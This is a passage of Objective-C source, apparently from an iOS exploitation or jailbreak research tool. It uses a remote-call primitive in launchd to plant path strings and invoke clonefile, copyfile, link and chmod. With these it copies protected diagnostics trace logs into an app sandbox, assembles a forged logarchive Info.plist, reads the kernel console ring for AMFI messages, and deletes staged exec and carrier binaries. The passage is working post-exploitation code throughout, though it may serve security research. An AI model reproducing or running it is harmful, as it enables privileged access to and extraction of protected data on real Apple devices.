                                    BOOL planted = KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathA, sp.UTF8String) &&
                                                   KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathB, dp.UTF8String);
                                    if (planted) {
                                        if (uuMethod == 1 && cloneFn) {
                                            uint64_t la[3] = { pathA, pathB, 0 };
                                            cleanCall = KPRSessionCallQuiet(&ls, cloneFn, la, 3, NULL, 0, &retV);
                                        } else if ((uuMethod == 2 || uuMethod == 3) && copyFn) {
                                            uint64_t ca[4] = { pathA, pathB, 0, uuMethodFlags };
                                            cleanCall = KPRSessionCallQuiet(&ls, copyFn, ca, 4, NULL, 0, &retV);
                                        } else if (uuMethod == 4) {
                                            uint64_t la[2] = { pathA, pathB };
                                            cleanCall = KPRSessionCallQuiet(&ls, linkFn, la, 2, NULL, 0, &retV);
                                        }
                                    }
                                    if (cleanCall && KPRRetInt32(retV) == 0) {
                                        uuOK++;
                                        if ([sub isEqualToString:@"dsc"] && uuDscLog.length < 3000) {
                                            [uuDscLog appendFormat:@"dsc/%@ OK; ", fnS];
                                        }
                                    } else {
                                        BOOL fbDone = NO;
                                        if (copyFn && planted && uuMethod != 3) {
                                            uint64_t ca[4] = { pathA, pathB, 0, cfDataFlags };
                                            uint64_t fr = 0;
                                            if (KPRSessionCallQuiet(&ls, copyFn, ca, 4, NULL, 0, &fr) && KPRRetInt32(fr) == 0) {
                                                fbDone = YES;
                                                uuFallbackOK++;
                                            }
                                        }
                                        if (!fbDone) {
                                            uuFail++;
                                            if (uuFailSamples.length < 1200) {
                                                [uuFailSamples appendFormat:@"%@/%@ ret=%d clean=%d m=%lu; ", sub, fnS, (int)KPRRetInt32(retV), cleanCall, (unsigned long)uuMethod];
                                            }
                                        }
                                    }
                                    if ([fm fileExistsAtPath:dp]) {
                                        int rfd = open(dp.fileSystemRepresentation, O_RDONLY);
                                        if (rfd >= 0) close(rfd);
                                        else if (ldCtx.chmodFn) {
                                            uint64_t cha[2] = { pathB, 0644 }, chr = 0;
                                            KPRSessionCallQuiet(&ls, ldCtx.chmodFn, cha, 2, NULL, 0, &chr);
                                        }
                                    }
                                }
                            }
                            off += reclen;
                            if ((++entriesSinceClock & 0x3F) == 0) {
                                if (CFAbsoluteTimeGetCurrent() - uuT0 > uuCopyMaxSec || !ls.havePending) { uuTimeUp = 1; break; }
                            }
                        }
                    }
                    {
                        uint64_t c1[1] = {(uint64_t)(int64_t)sfd}, cr1 = 0;
                        KPRSessionCallQuiet(&ls, lCloseFn, c1, 1, NULL, 0, &cr1);
                        if (dfd >= 0) { uint64_t c2[1] = {(uint64_t)(int64_t)dfd}, cr2 = 0; KPRSessionCallQuiet(&ls, lCloseFn, c2, 1, NULL, 0, &cr2); }
                    }
                    uuDirsDone++;
                }
            } @finally {
                if (dumpFd >= 0) { uint64_t ca[1] = {(uint64_t)(int64_t)dumpFd}, cr = 0; KPRSessionCallQuiet(&ls, lCloseFn, ca, 1, NULL, 0, &cr); }
                if (errFd >= 0) { uint64_t ca[1] = {(uint64_t)(int64_t)errFd}, cr = 0; KPRSessionCallQuiet(&ls, lCloseFn, ca, 1, NULL, 0, &cr); }
                if (localDumpFd >= 0) close(localDumpFd);
                if (localErrFd >= 0) close(localErrFd);
                if (uuDirentBuf) free(uuDirentBuf);
            }
            unlink(uuDumpPath.fileSystemRepresentation);
            unlink(errPath.fileSystemRepresentation);

            KPXT4Out(report, @"uuFull v7.9 summary marker=%s method=%lu dirsSeq=%lu dirsDone=%lu dirsFail=%lu ok=%lu fallbackOK=%lu fail=%lu badRec=%lu timeUp=%lu elapsed=%.1fs pending=%d",
                     "txm79-uu-full", (unsigned long)uuMethod, (unsigned long)uuSeq.count, (unsigned long)uuDirsDone, (unsigned long)uuDirsFailed,
                     (unsigned long)uuOK, (unsigned long)uuFallbackOK, (unsigned long)uuFail, (unsigned long)uuBadRec,
                     (unsigned long)uuTimeUp, CFAbsoluteTimeGetCurrent() - uuT0, ls.havePending);
            KPXT4Out(report, @"uuFull dsc done: %@", uuDscLog.length ? uuDscLog : @"<none>");
            if (uuFailSamples.length) KPXT4Out(report, @"uuFull failures sample: %@", uuFailSamples);

            {
                NSUInteger hexFilesTotal = 0, hexDirsNonEmpty = 0;
                unsigned long long hexBytesTotal = 0;
                for (NSString *sub in orderedUuDirs) {
                    if ([sub isEqualToString:@"dsc"] || [sub isEqualToString:@"dsc1"]) continue;
                    NSString *dd = [archiveRoot stringByAppendingPathComponent:sub];
                    NSArray *fl = [fm contentsOfDirectoryAtPath:dd error:nil];
                    if (fl.count) hexDirsNonEmpty++;
                    for (NSString *fn in fl) {
                        if ([fn hasPrefix:@"."]) continue;
                        hexFilesTotal++;
                        unsigned long long sz = [(NSNumber *)[[fm attributesOfItemAtPath:[dd stringByAppendingPathComponent:fn] error:nil] objectForKey:NSFileSize] unsignedLongLongValue];
                        hexBytesTotal += sz;
                    }
                }
                NSString *dscDir = [archiveRoot stringByAppendingPathComponent:@"dsc"];
                NSArray *dscFiles = [fm contentsOfDirectoryAtPath:dscDir error:nil];
                NSMutableString *dscInfo = [NSMutableString string];
                unsigned long long dscBytes = 0;
                NSUInteger dscReal = 0;
                for (NSString *fn in dscFiles ?: @[]) {
                    if ([fn hasPrefix:@"."]) continue;
                    dscReal++;
                    unsigned long long sz = [(NSNumber *)[[fm attributesOfItemAtPath:[dscDir stringByAppendingPathComponent:fn] error:nil] objectForKey:NSFileSize] unsignedLongLongValue];
                    dscBytes += sz;
                    if (dscInfo.length < 400) [dscInfo appendFormat:@"%@=%llu ", fn, sz];
                }
                KPXT4Out(report, @"uuArchive local verify: hexDirsNonEmpty=%lu hexFiles=%lu hexBytes=%llu dscFiles=%lu dscBytes=%llu {%@}",
                         (unsigned long)hexDirsNonEmpty, (unsigned long)hexFilesTotal, hexBytesTotal, (unsigned long)dscReal, dscBytes, dscInfo);
            }

            {
                NSString *diagRootDir = @"/var/db/diagnostics";
                NSMutableString *ioDL = [[NSMutableString alloc] init];
                NSMutableDictionary<NSString *, NSNumber *> *dRTmap = nil;
                NSString *dRNote = nil;
                NSArray *dRootNms = KPXT_LdListDir(&ldCtx, diagRootDir, &dRTmap, &dRNote, dirDump3, ioDL);
                NSMutableArray<NSString *> *rootTraceNames = [NSMutableArray array];
                NSMutableString *rootFilesDesc = [NSMutableString string];
                for (NSString *nm in dRootNms) {
                    if ([nm hasPrefix:@"."]) continue;
                    NSNumber *tp = dRTmap[nm];
                    if (tp && [tp unsignedIntValue] == 4) continue;
                    if (rootFilesDesc.length < 600) [rootFilesDesc appendFormat:@"%@ ", nm];
                    if ([nm hasSuffix:@".tracev3"]) [rootTraceNames addObject:nm];
                }
                [rootTraceNames sortUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
                    if ([a isEqualToString:@"logdata.LiveData.tracev3"]) return NSOrderedAscending;
                    if ([b isEqualToString:@"logdata.LiveData.tracev3"]) return NSOrderedDescending;
                    return [a compare:b];
                }];
                for (NSString *fn in rootTraceNames) {
                    if (!ls.havePending) break;
                    NSString *sp = [diagRootDir stringByAppendingPathComponent:fn];
                    NSString *dp = [archiveRoot stringByAppendingPathComponent:fn];
                    uint64_t cr = 0;
                    BOOL cOk = NO;
                    if (copyFn && KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathA, sp.UTF8String) &&
                        KPRPlantStringQuiet(&ls, ldCtx.setjmpFn, pathB, dp.UTF8String)) {
                        uint64_t ca[4] = { pathA, pathB, 0, cfDataFlags };
                        cOk = KPRSessionCallQuiet(&ls, copyFn, ca, 4, NULL, 0, &cr) && (KPRRetInt32(cr) == 0);
                    }
                    if (!cOk) {
                        NSMutableString *ioLC = [[NSMutableString alloc] init];
                        size_t lcp = 0;
                        int64_t lfs = 0;
                        KPXT_LdCopyHeadTail(&ldCtx, sp, dp, 256ULL * 1024ULL * 1024ULL, 0ULL, &lcp, &lfs, ioLC);
                    }
                    unsigned long long dsz = [(NSNumber *)[[fm attributesOfItemAtPath:dp error:nil] objectForKey:NSFileSize] unsignedLongLongValue];
                    KPXT4Out(report, @"liveCopy %@ copyRet=%d dstSize=%llu", fn, (int)KPRRetInt32(cr), dsz);
                }
                KPXT4Out(report, @"diag root regular files: %@ {note=%@}", rootFilesDesc, dRNote);
            }

            if (ls.havePending) {
                NSMutableString *ioRP = [[NSMutableString alloc] init];
                NSString *pSrcDir = @"/var/db/diagnostics/Persist";
                NSString *pDstDir = [archiveRoot stringByAppendingPathComponent:@"Persist"];
                NSMutableDictionary<NSString *, NSNumber *> *ptMap = nil;
                NSString *pNote = nil;
                NSArray *pnames = KPXT_LdListDir(&ldCtx, pSrcDir, &ptMap, &pNote, dirDump3, ioRP);
                NSMutableArray *pcands = [NSMutableArray array];
                for (NSString *nm in pnames ?: @[]) {
                    if ([nm hasPrefix:@"."] || ![nm hasSuffix:@".tracev3"]) continue;
                    [pcands addObject:nm];
                }
                [pcands sortUsingComparator:^NSComparisonResult(NSString *a, NSString *b) { return [b compare:a]; }];
                NSUInteger rt = 0;
                for (NSString *nm in pcands) {
                    if (rt >= 8 || !ls.havePending) break;
                    NSString *sp = [pSrcDir stringByAppendingPathComponent:nm];
                    NSString *dp = [pDstDir stringByAppendingPathComponent:nm];
                    size_t ccp = 0;
                    int64_t fsz = 0;
                    BOOL rok = KPXT_LdCopyHeadTail(&ldCtx, sp, dp, 32ULL * 1024ULL * 1024ULL, 1ULL, &ccp, &fsz, ioRP);
                    KPXT4Out(report, @"arcReCopy %@/%@ ok=%d fsize=%lld copied=%zu", @"Persist", nm, rok, (long long)fsz, ccp);
                    rt++;
                }
                KPXT4Out(report, @"persist tail re-copy done count=%lu pending=%d", (unsigned long)rt, ls.havePending);
                KPXT6FlushBuf(ioRP);
            }

            // Build proper reference Info.plist (OSArchiveVersion=5 schema)
            char buuid[64] = {0};
            size_t bs = sizeof(buuid) - 1;
            NSString *bootUUID = nil;
            if (sysctlbyname("kern.bootuuid", buuid, &bs, NULL, 0) == 0 && bs > 0) {
                buuid[bs] = 0;
                bootUUID = [[NSString stringWithUTF8String:buuid] uppercaseString];
            }
            if (!bootUUID.length) bootUUID = [[NSUUID UUID] UUIDString];

            uint64_t nowCt = mach_absolute_time();
            mach_timebase_info_data_t mtb = {0, 0};
            mach_timebase_info(&mtb);
            if (mtb.denom != 0) nowCt = (nowCt * mtb.numer) / mtb.denom;
            uint64_t nowWall = (uint64_t)([[NSDate date] timeIntervalSince1970] * 1000000000.0);
            uint64_t backNs = (uint64_t)(2.0 * 3600.0 * 1e9);
            uint64_t ctOld = nowCt > backNs ? (nowCt - backNs) : 0;
            uint64_t wallOld = nowWall > backNs ? (nowWall - backNs) : 0;
            uint64_t ctEnd = nowCt + (uint64_t)(600.0 * 1e9);
            uint64_t wallEnd = nowWall + (uint64_t)(600.0 * 1e9);

            NSDictionary *endRef = @{@"ContinuousTime": @(ctEnd), @"WallTime": @(wallEnd), @"UUID": bootUUID};
            NSDictionary *oldRef = @{@"ContinuousTime": @(ctOld), @"WallTime": @(wallOld), @"UUID": bootUUID};
            NSDictionary *ttlSub = @{@"ContinuousTime": @(ctOld), @"UUID": bootUUID};
            NSDictionary *ttlDict = @{@"ttl01": ttlSub, @"ttl03": ttlSub, @"ttl07": ttlSub, @"ttl14": ttlSub, @"ttl30": ttlSub};
            NSDictionary *oldestOnly = @{@"OldestTimeRef": oldRef};

            NSDictionary *arcInfo = @{
                @"ArchiveIdentifier": [[NSUUID UUID] UUIDString],
                @"EndTimeRef": endRef,
                @"HighVolumeMetadata": oldestOnly,
                @"HighVolumeSizeLimit": @(67108864ULL),
                @"LiveMetadata": oldestOnly,
                @"OSArchiveVersion": @5,
                @"OSLoggingSupportProject": @"libtrace-1815.0.16",
                @"OSLoggingSupportVersion": @1815.0,
                @"PersistMetadata": oldestOnly,
                @"PersistSizeLimit": @(67108864ULL),
                @"SignpostMetadata": oldestOnly,
                @"SignpostSizeLimit": @(67108864ULL),
                @"SourceIdentifier": [[NSUUID UUID] UUIDString],
                @"SpecialMetadata": @{@"OldestTimeRef": oldRef, @"TTL": ttlDict},
                @"SpecialSizeLimit": @(67108864ULL),
            };
            NSString *infoPlistPath = [archiveRoot stringByAppendingPathComponent:@"Info.plist"];
            BOOL ipOK = [arcInfo writeToFile:infoPlistPath atomically:YES];
            unsigned long ipLen = (unsigned long)[[NSData dataWithContentsOfFile:infoPlistPath] length];
            KPXT4Out(report, @"logarchive assembled at %@ Info.plist ok=%d bytes=%lu bootUUID=%@", archiveRoot, ipOK, ipLen, bootUUID);
            unlink(dirDump3.fileSystemRepresentation);
            if (lsStarted && ls.active && ls.havePending) {
                NSString *destO = [docsDir stringByAppendingPathComponent:@"txm_osca"];
                NSMutableString *ioOSCA = [[NSMutableString alloc] init];
                NSString *oArc = KPXT_LdRunOfficialOSLogArchive(&ldCtx, destO, ioOSCA);
                KPXT4Out(report, @"official OSLogCreateArchive result=%@ sessionPending=%d active=%d", oArc ?: @"<none>", ls.havePending, ls.active);
                KPXT6FlushBuf(ioOSCA);
            }

        } @finally {
            KPXT6FlushBuf(srep);
            if (lsStarted && ls.active) {
                if (lbuf && ls.havePending) {
                    uint64_t freeFn = KPRTargetFn(KPRFnAddr("free"), ldFnAdjust);
                    uint64_t fa[1] = { lbuf };
                    uint64_t fr = 0;
                    NSMutableString *frep = [[NSMutableString alloc] init];
                    KPRSessionCall(&ls, freeFn, fa, 1, NULL, 0, 5000, &fr, frep, "txm70.free");
                    KPXT6FlushBuf(frep);
                    lbuf = 0;
                }
                NSMutableString *srep2 = [[NSMutableString alloc] init];
                BOOL clean = KPRSessionStop(&ls, srep2, "txm77-ld");
                lsStarted = NO;
                KPXT4Out(report, @"launchd classic session stop clean=%d", clean);
                KPXT6FlushBuf(srep2);
            }
            unlink([docsDir stringByAppendingPathComponent:@"txm72_stage_exec.bin"].fileSystemRepresentation);
            unlink([docsDir stringByAppendingPathComponent:@"txm72_stage_prof.bin"].fileSystemRepresentation);
            unlink([docsDir stringByAppendingPathComponent:@"txm72_stage_info.plist"].fileSystemRepresentation);
            unlink([docsDir stringByAppendingPathComponent:@"txm72_carrier_copy.bin"].fileSystemRepresentation);
        }
            if (haveLastAfterRing) {
                KPXT6CRing afterStop = {0};
                if (KPXT6CRingRead(&afterStop, slide)) {
                    uint32_t postB = 0;
                    NSString *postTxt = KPXT6CRingDelta(&lastAfterRing, &afterStop, &postB);
                    NSString *postAmfi = postTxt ? KPXT6ExtractAMFILines(postTxt, 80) : @"";
                    if (postAmfi.length) {
                        for (NSString *ln in [postAmfi componentsSeparatedByString:@"\n"]) {
                            if (allAmfiLines.count >= 500) break;
                            [allAmfiLines addObject:[NSString stringWithFormat:@"[post-stop] %@", ln]];
                        }
                    }
                    KPXT4Out(report, @"post-stop CRING deltaBytes=%u amfiHit=%d", postB, postAmfi.length > 0);
                } else {
                    KPXT4Out(report, @"post-stop CRING read failed");
                }
            }
    } @finally {
        KPS3EndBulkSession(bulkActive, report);
    }

    KPXT4SetDurableStage(@"v76_oslog_async_start");
    __block NSString *osOut = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            NSString *r = KPXT7RunOSLogPostBlock(docsDir);
            osOut = r;
            dispatch_semaphore_signal(sem);
        }
    });
    long wres = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(80.0 * NSEC_PER_SEC)));
    KPXT4SetDurableStage(wres == 0 ? @"v76_oslog_async_done" : @"v76_oslog_async_timeout");
    if (wres == 0 && osOut) {
        [report appendString:osOut];
    } else {
        KPXT4Out(report, @"OSLog post-block timed out after 80s (worker left in-process; report saved cleanly)");
    }
    return report;
}

@end
